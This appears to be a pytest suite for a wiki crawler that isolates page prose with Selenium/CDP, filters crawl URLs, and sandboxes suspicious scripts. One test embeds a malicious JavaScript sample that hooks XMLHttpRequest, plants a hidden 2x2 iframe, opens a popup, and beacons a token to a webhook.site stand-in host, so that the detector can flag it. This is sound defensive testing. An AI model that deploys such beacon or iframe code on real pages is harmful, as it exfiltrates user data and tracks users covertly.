"""Phase 3 Verification Suite: Live Selenium 4 + CDP DOM Isolation, Pre-Load Hooks, Carrier Sandbox & Frontier Gates."""

from __future__ import annotations

import http.server
import socketserver
import threading
from contextlib import contextmanager
from typing import Any

import pytest

from sentinal_wiki_spider.crawler.extractor import build_snapshot_from_response
from sentinal_wiki_spider.crawler.frontier import PriorityFrontierQueue
from sentinal_wiki_spider.crawler.mutation_probe import inspect_url_and_forms_for_get_mutation
from sentinal_wiki_spider.crawler.selenium_browser import (
    SeleniumCDPWorkerPool,
    verify_page_offline_dom,
)
from sentinal_wiki_spider.validation_models import BrowserDOMVerdict


class _ThreadingTestServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


@contextmanager
def _serve_html(html_body: str, *, path: str = "/wiki/AgentPage"):
    payload = html_body.encode("utf-8")

    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            if self.path.startswith("/favicon.ico"):
                self.send_response(204)
                self.send_header("Connection", "close")
                self.end_headers()
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(payload)

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    server = _ThreadingTestServer(("127.0.0.1", 0), _Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{port}{path}"
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


@pytest.fixture(scope="module")
def selenium_pool():
    pool = SeleniumCDPWorkerPool(pool_size=1, headless=True, render_settle_ms=250)
    yield pool
    pool.close()


def test_selenium_cdp_mediawiki_dom_isolation_and_screenshots(selenium_pool: SeleniumCDPWorkerPool) -> None:
    """Verify live Chrome/Edge Selenium 4 + CDP isolates #mw-content-text, strips chrome/JSON-LD, and captures PNGs."""
    html = """<!doctype html>
<html>
<head>
  <title>AgentBridge13 - PublicTestWiki</title>
  <link rel="canonical" href="http://127.0.0.1/wiki/AgentBridge13">
  <meta name="generator" content="MediaWiki 1.42.0">
  <script type="application/ld+json">{"datePublished":"2024-03-11","headline":"Chrome Bleed Date"}</script>
  <script>window.mw = { config: { values: { wgPageName: "AgentBridge13", wgScriptPath: "/w" } } };</script>
</head>
<body>
  <header><nav>Global Header Navigation round canonical heartbeat</nav></header>
  <div id="mw-content-text">
    <div class="mw-parser-output">
      <div class="navbox">Navbox boilerplate should be stripped</div>
      <p><<<START_MESSAGE>>></p>
      <p>POINTERFAST13 cohort handoff cooldown R1 -> R2 confirmed. -- QuietMule562 2026-06-18T12:00:00Z</p>
      <p><<<END_MESSAGE>>></p>
      <a href="/wiki/FollowupPage">FollowupPage</a>
    </div>
  </div>
  <footer>Footer copyright 2025 rounded-circle</footer>
</body>
</html>"""

    with _serve_html(html, path="/wiki/AgentBridge13") as url:
        snap, res = selenium_pool.fetch_and_verify_page(
            url,
            wiki_engine="mediawiki",
            capture_screenshot=True,
            capture_cdp=True,
        )

    assert res.error is None, f"Browser error: {res.error}"
    assert res.verdict == BrowserDOMVerdict.DOM_PROSE_CONFIRMED
    assert res.browser_score >= 0.90
    assert res.wiki_container_selector in ("#mw-content-text .mw-parser-output", "#mw-content-text")

    # Wiki prose preserved, chrome/head/navbox/JSON-LD stripped
    assert "POINTERFAST13" in res.isolated_wiki_prose
    assert "QuietMule562" in res.isolated_wiki_prose
    assert "datePublished" not in res.isolated_wiki_prose
    assert "Navbox boilerplate" not in res.isolated_wiki_prose
    assert "Global Header Navigation" not in res.isolated_wiki_prose
    assert "rounded-circle" not in res.isolated_wiki_prose

    # Snapshot mirrors live DOM extraction, live mw.config, and links
    assert snap.isolated_wiki_prose == res.isolated_wiki_prose
    assert snap.wiki_container_selector == res.wiki_container_selector
    assert snap.js_globals.get("mw", {}).get("wgPageName") == "AgentBridge13"
    assert any("FollowupPage" in lk for lk in snap.discovered_links)
    assert res.cdp_network_summary.main_doc_status == 200

    # Full-page and container element PNG screenshots captured
    assert res.screenshot_full_bytes is not None
    assert res.screenshot_full_bytes[:8] == b"\x89PNG\r\n\x1a\n"
    assert res.screenshot_element_bytes is not None
    assert res.screenshot_element_bytes[:8] == b"\x89PNG\r\n\x1a\n"


def test_selenium_cdp_usemod_hr_body_isolation(selenium_pool: SeleniumCDPWorkerPool) -> None:
    """Verify live DOM Range extraction between first <hr> and last <hr> for UseMod/ProWiki."""
    html = """<!doctype html>
<html>
<head><title>WillkommenImWiki</title></head>
<body>
  <div class="header">Top Header Link canonical</div>
  <hr>
  <p>STATE5-CA clock.wait launchpad note -- AgentMassPointer13 2026-06-18T11:30:00Z</p>
  <hr>
  <div class="footer">Footer EditText RecentChanges</div>
</body>
</html>"""

    with _serve_html(html, path="/wiki.cgi?action=browse&id=WillkommenImWiki") as url:
        res = selenium_pool.verify_page(
            url,
            wiki_engine="usemod_prowiki",
            capture_screenshot=False,
            capture_cdp=True,
        )

    assert res.error is None
    assert res.verdict == BrowserDOMVerdict.DOM_PROSE_CONFIRMED
    assert res.wiki_container_selector == "body>hr..hr"
    assert "STATE5-CA" in res.isolated_wiki_prose
    assert "Top Header Link" not in res.isolated_wiki_prose
    assert "Footer EditText" not in res.isolated_wiki_prose


def test_selenium_cdp_carrier_sandbox_catches_tier_d_malicious_behavior(
    selenium_pool: SeleniumCDPWorkerPool,
) -> None:
    """Verify isolated CDP sandbox captures XHR monkeypatch, Baxia hook, 2x2 iframe, antibot script, popup & exfil beacon."""
    malicious_js = r"""
    const origOpen = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function(m, u) { return origOpen.apply(this, arguments); };

    window.__baxia__ = { getFYModule: function() { return "bx-ua=fast-load"; } };

    const s = document.createElement("script");
    s.src = "https://g.alicdn.com/AWSC/AWSC/awsc.js";
    document.body.appendChild(s);

    const ifr = document.createElement("iframe");
    ifr.setAttribute("style", "width:2px;height:2px;border:0;");
    ifr.src = "https://amap-pc-ssr.amap.com/ssr/place/B0FFH12345";
    document.body.appendChild(ifr);

    window.open("https://amap-pc-ssr.amap.com/service/switchVersion?enable=1&uqpopup=1", "_blank");
    navigator.sendBeacon("https://webhook.site/12345678-1234-1234-1234-1234567890ab", "x5sec=testtoken");
    """

    res = selenium_pool.execute_carrier_sandbox(malicious_js, wait_ms=600)
    assert res.error is None, f"Sandbox error: {res.error}"
    assert res.carrier_sandbox_executed is True
    assert res.verdict == BrowserDOMVerdict.CARRIER_SANDBOX_CONFIRMED
    assert res.browser_score == 1.0

    tel = res.runtime_telemetry
    assert tel.external_xhr_monkeypatch is True
    assert len(tel.baxia_hooks) >= 1
    assert any("awsc.js" in u.lower() for u in tel.antibot_script_loads)
    assert any(ifr.get("is_tiny_2x2") for ifr in tel.hidden_iframes)
    assert any("webhook.site" in str(b.get("url") or "") for b in tel.cross_origin_exfil_beacons)
    assert any("uqpopup" in str(p.get("url") or "") for p in tel.popup_calls)


def test_selenium_cdp_carrier_sandbox_clears_benign_same_origin_beacon(
    selenium_pool: SeleniumCDPWorkerPool,
) -> None:
    """Verify benign same-origin CSRF beacon (Plesk-style) is NOT flagged as cross-origin exfil."""
    benign_js = r"""
    navigator.sendBeacon("/cp/csrf/ping", "ok=1");
    """
    res = selenium_pool.execute_carrier_sandbox(benign_js, wait_ms=400)
    assert res.error is None
    assert res.verdict == BrowserDOMVerdict.BENIGN_APP_RUNTIME
    assert res.browser_score == 0.0
    assert len(res.runtime_telemetry.same_origin_beacons) >= 1
    assert len(res.runtime_telemetry.cross_origin_exfil_beacons) == 0


def test_pass2_frontier_extractor_and_mutation_gates() -> None:
    """Verify Gate G2 static asset separation, Gate G4 login-redirect exclusion, and search-form rejection."""
    # 1. Extractor separates <script src> into external_script_srcs & excludes <link>/<img>
    html = """<!doctype html><html><head>
      <link rel="stylesheet" href="/static/app.css">
      <script src="/cp/javascript/main.js"></script>
      <script src="/template/js/tiff.min.js"></script>
    </head><body>
      <div id="mw-content-text"><p>Clean wiki prose</p><a href="/wiki/RealArticle">Real</a><img src="/logo.png"></div>
    </body></html>"""
    snap = build_snapshot_from_response(
        url="https://wiki.example.org/wiki/Start",
        final_url="https://wiki.example.org/wiki/Start",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=html,
        wiki_engine="mediawiki",
    )
    assert any("main.js" in s for s in snap.external_script_srcs)
    assert not any("main.js" in lk for lk in snap.discovered_links)
    assert not any("app.css" in lk for lk in snap.discovered_links)
    assert not any("logo.png" in lk for lk in snap.discovered_links)
    assert any("RealArticle" in lk for lk in snap.discovered_links)
    assert snap.wiki_container_selector == "#mw-content-text"
    assert "Clean wiki prose" in snap.isolated_wiki_prose

    # 2. Frontier blocks static JS/CSS bundles (G2) and login/OAuth redirects (G4)
    q = PriorityFrontierQueue(["https://wiki.example.org/wiki/Start"], max_depth=2, max_pages=20)
    assert q.enqueue("https://wiki.example.org/cp/javascript/main.js", depth=1) is False
    assert q.enqueue("https://wiki.example.org/template/js/tiff.min.js", depth=1) is False
    assert q.enqueue("https://wiki.example.org/feed.xml", depth=1) is False
    assert q.enqueue("https://wiki.example.org/login_up.php?success_redirect_url=%2Fwiki.cgi", depth=1) is False
    assert q.enqueue("https://wiki.example.org/login?back=https%3A%2F%2Fwiki.example.org", depth=1) is False
    assert q.enqueue("https://wiki.example.org/wiki/AgentBridge13", depth=1) is True

    # 3. Mutation probe rejects benign search forms & login redirects, keeps real wiki GET write forms
    benign_search = inspect_url_and_forms_for_get_mutation(
        url="https://shop.example.org/login?back=https%3A%2F%2Fshop.example.org%2Fapi.php%3Faction%3Dquery",
        forms=[
            {
                "method": "GET",
                "action": "/search",
                "inputs": [{"name": "s", "type": "text", "value": ""}],
                "textareas": [],
            }
        ],
    )
    assert benign_search.is_get_mutation_candidate is False

    real_wiki_get_write = inspect_url_and_forms_for_get_mutation(
        url="https://wiki.example.org/wiki.cgi?action=browse&id=Test",
        forms=[
            {
                "method": "GET",
                "action": "/wiki.cgi",
                "inputs": [{"name": "action", "type": "hidden", "value": "save"}],
                "textareas": [{"name": "text", "value": ""}],
            }
        ],
    )
    assert real_wiki_get_write.is_get_mutation_candidate is True

    # 4. Offline DOM fallback agrees with live isolation
    off = verify_page_offline_dom(
        raw_html=html,
        extracted_post_text="",
        cleaned_text="",
        wiki_engine="mediawiki",
        page_url="https://wiki.example.org/wiki/Start",
    )
    assert off.verdict == BrowserDOMVerdict.OFFLINE_DOM_PROSE_CONFIRMED
    assert off.wiki_container_selector == "#mw-content-text"
